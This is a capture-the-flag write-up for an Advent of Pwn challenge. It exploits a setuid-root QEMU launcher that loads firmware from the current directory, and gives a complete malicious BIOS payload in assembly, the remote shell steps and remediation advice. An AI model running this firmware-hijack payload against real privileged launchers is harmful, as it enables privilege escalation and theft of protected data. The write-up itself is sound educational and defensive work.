---
title: "Advent of Pwn — Day 02: An Elf's Current Workbench"
description: "The elves share a floppy that normally boots an animated Christmas tree. On some machines, it fails before the floppy is read. The challenge provides a setuid-root launcher that boots the floppy in QEMU and…"
published: "2026-12-02"
updated: "2026-12-02"
event: "advent-of-pwn"
category: "Binary Exploitation"
kind: "writeup"
status: "solved"
tags: ["Binary Exploitation", "advent-of-pwn", "Writeup"]
readingTime: 4
wordCount: 825
featured: true
sourcePath: "~/ctf/advent-of-pwn/day-02-an-elfs-current-workbench/WRITEUP.md"
---

# Advent of Pwn — Day 02: An Elf's Current Workbench

## Challenge overview

The elves share a floppy that normally boots an animated Christmas tree. On some machines, it fails before the floppy is read. The challenge provides a setuid-root launcher that boots the floppy in QEMU and places the flag in guest memory.

The objective is to read the flag even though both the launcher arguments and floppy image are fixed.

## Flag

```text
pwn.college{A5MKf0n3CFmM-kHsQOtIkTxApGE.0VM1gzNywyNyQzM3EzW}
```

## Provided files

The remote `/challenge` directory contains:

| File | Description |
| --- | --- |
| `boot` | Setuid-root shell script that invokes QEMU |
| `boot.img` | 512-byte x86 BIOS boot sector |

The launcher is:

```sh
#!/usr/bin/exec-suid -- /bin/bash -p
exec /usr/bin/qemu-system-x86_64 \
    -machine pc,accel=kvm:tcg -smp 1 -m 128M \
    -no-user-config -nodefaults -display none -monitor none -nic none \
    -serial stdio -no-reboot \
    -drive file=/challenge/boot.img,if=floppy,format=raw,readonly=on \
    -device loader,file=/flag,addr=0x100000,force-raw=on
```

Important properties:

- The floppy is read-only and stored in a root-owned directory.
- There is no monitor or network device.
- Serial input/output is attached to the invoking terminal.
- The `loader` device copies `/flag` to guest physical address `0x100000` before startup.
- QEMU runs with effective UID 0, so code execution in the guest can read the loaded flag without defeating host filesystem permissions.

## Boot-sector analysis

Disassembling the image as 16-bit x86 shows a small, self-contained program:

```bash
objdump -D -b binary -m i8086 boot.img
```

Its behavior is:

1. Initialize the stack and COM1 through BIOS service `int 14h`.
2. Read the BIOS clock through `int 1ah`.
3. Seed a 16-bit xorshift PRNG.
4. Draw a four-light Christmas tree using serial output.
5. Periodically change the lights and repeat forever.

The image contains no input-processing routine and no memory access to `0x100000`. It cannot be used as a prebuilt flag-reading payload. The useful attack surface is therefore before floppy boot, matching the challenge description.

## Vulnerability: current-directory BIOS hijacking

QEMU looks up firmware files by name. For `bios-256k.bin`, its first search location is the process's current working directory. Only when that lookup fails does it search system locations such as `/usr/share/seabios`.

This was confirmed locally with `strace` using the challenge's QEMU configuration:

```text
access("bios-256k.bin", R_OK)   = -1 ENOENT
access("/usr/bin/../share/qemu-firmware/bios-256k.bin", R_OK) = -1 ENOENT
access("/usr/bin/../share/ipxe/qemu/bios-256k.bin", R_OK) = -1 ENOENT
access("/usr/bin/../share/seavgabios/bios-256k.bin", R_OK) = -1 ENOENT
access("/usr/bin/../share/seabios/bios-256k.bin", R_OK) = 0
openat(AT_FDCWD, "/usr/bin/../share/seabios/bios-256k.bin", ...) = 15
```

The setuid launcher does not change its working directory or pass `-bios`. Running `/challenge/boot` from a directory containing an attacker-supplied `bios-256k.bin` therefore causes privileged QEMU to load that file as firmware. No modification of `/challenge` is required.

This also explains the challenge wording: an unexpected BIOS is accessed before the floppy is clicked or read.

## BIOS image layout

The replacement firmware must be exactly 256 KiB. For a 256 KiB BIOS:

- QEMU maps the image at the top of the 32-bit address space.
- File offset `0x3fff0` corresponds to reset vector `0xfffffff0`.
- The low BIOS alias places the file's final 256 bytes at physical addresses `0xffff00` through `0xffffff`.

The exploit places its payload 256 bytes before the end of the file and stores this far jump at the reset vector:

```asm
jmp 0xf000:0xff00
```

The encoded bytes are:

```text
ea 00 ff 00 f0
```

Execution consequently starts at physical `0xffff00`, where the payload resides.

## Payload design

The payload needs to:

1. Disable interrupts.
2. Enable A20 so address bit 20 is not masked.
3. Read bytes beginning at physical `0x100000`.
4. Write each byte to COM1 at I/O port `0x3f8`.
5. Stop at a NUL byte or after a bounded 256-byte output.
6. Halt in a loop.

### Enabling A20 safely

The PC system-control port `0x92` provides a fast A20 control. Bit 1 enables A20, while bit 0 requests a system reset and must be cleared:

```asm
inb $0x92, %al
andb $0xfe, %al
orb $0x02, %al
outb %al, $0x92
```

### Real-mode addressing and KVM compatibility

The initial payload used a 32-bit offset with `ESI = 0x100000`. It worked under TCG but not KVM. KVM enforces the initial real-mode segment limit, so that offset faults; TCG accepted it.

The final payload avoids protected mode and keeps the offset within the real-mode limit by using:

```text
0xffff:0x0010 = 0xffff0 + 0x10 = 0x100000
```

Each later flag byte remains reachable by incrementing the 16-bit `SI` offset. This version was tested successfully under both TCG and KVM.

The complete payload is in `bios.S`:

```asm
.section .text
.code16
.global _start
_start:
    cli
    xorw %ax, %ax
    movw %ax, %ds

    inb $0x92, %al
    andb $0xfe, %al
    orb $0x02, %al
    outb %al, $0x92

    movw $0xffff, %ax
    movw %ax, %ds
    movw $0x10, %si
    movw $0x3f8, %dx
    movw $0x100, %cx

1:
    movb (%si), %al
    incw %si
    outb %al, %dx
    testb %al, %al
    jz 2f
    loop 1b

2:
    hlt
    jmp 2b
```

## Local validation

`solve.py` assembles the payload, constructs the 256 KiB BIOS image, and supports local and remote modes.

Build only:

```bash
python3 day-02-an-elfs-current-workbench/solve.py build
```

Local test:

```bash
python3 day-02-an-elfs-current-workbench/solve.py local
```

The local mode loads a dummy secret at `0x100000`. Verified output under TCG:

```text
pwn.college{LOCAL_BIOS_TEST_SUCCESS}
```

The same BIOS was then tested with the exact accelerator fallback setting, `accel=kvm:tcg`, and produced the dummy flag under KVM as well. This caught and eliminated the initial real-mode segment-limit bug before the final remote attempt.

## Remote exploitation

Run:

```bash
python3 day-02-an-elfs-current-workbench/solve.py remote
```

The script sends the locally built image over SSH standard input. The remote command:

1. Creates a temporary directory.
2. Writes standard input to `bios-256k.bin` in that directory.
3. Changes into it.
4. Runs `/challenge/boot` under a three-second timeout.
5. Removes the temporary directory on exit.

The essential remote shell operation is:

```bash
d=$(mktemp -d /tmp/elf-bios.XXXXXX)
cat >"$d/bios-256k.bin"
cd "$d"
timeout 3 /challenge/boot
```

Verified flag output:

```text
pwn.college{A5MKf0n3CFmM-kHsQOtIkTxApGE.0VM1gzNywyNyQzM3EzW}
```

The subsequent QEMU timeout message is expected because the payload ends in a halt loop.

## Remediation

A privileged launcher must not search attacker-controlled locations for executable firmware. Suitable fixes include:

- Pass `-bios /absolute/root-owned/path/to/bios-256k.bin` explicitly.
- Change to a root-owned working directory before launching QEMU.
- Remove the current directory from QEMU's firmware search path for privileged executions.
- Avoid running the emulator with elevated privileges; read the flag through a narrowly scoped broker instead.

The central issue is not the boot sector. It is privileged execution of firmware selected through an attacker-influenced current working directory.
